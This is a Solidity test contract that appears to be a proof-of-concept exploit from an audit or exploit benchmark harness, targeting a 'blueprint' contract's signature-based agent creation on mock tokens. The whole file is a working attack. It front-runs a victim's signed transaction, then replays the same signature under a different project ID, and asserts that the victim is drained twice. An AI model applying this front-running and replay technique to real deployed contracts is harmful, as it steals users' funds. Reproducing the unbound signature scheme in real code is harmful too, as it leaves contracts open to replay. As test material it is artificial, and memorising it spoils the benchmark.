// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_366_L04_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xB0B;
    uint256 constant COST = 100e18;
    address victim;
    address attacker;

    function _setup() private {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xBAD);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);
        _setup();
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 pid1 = keccak256("pid1");
        bytes32 pid2 = keccak256("pid2");
        string memory prop = "proposal";
        string memory url = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid1, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Attacker front-runs victim's pending signed transaction
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid1, prop, address(0), url, address(mockToken), sig);

        // Victim's original transaction now reverts
        vm.prank(victim);
        vm.expectRevert();
        blueprint.createAgentWithTokenWithSig(pid1, prop, address(0), url, address(mockToken), sig);

        // Attacker replays the same signature with a different projectId
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid2, prop, address(0), url, address(mockToken), sig);

        // Harmful outcome: victim drained twice
        assertLe(mockToken.balanceOf(victim), 1000e18 - 2 * COST, "victim not drained twice");
    }
}
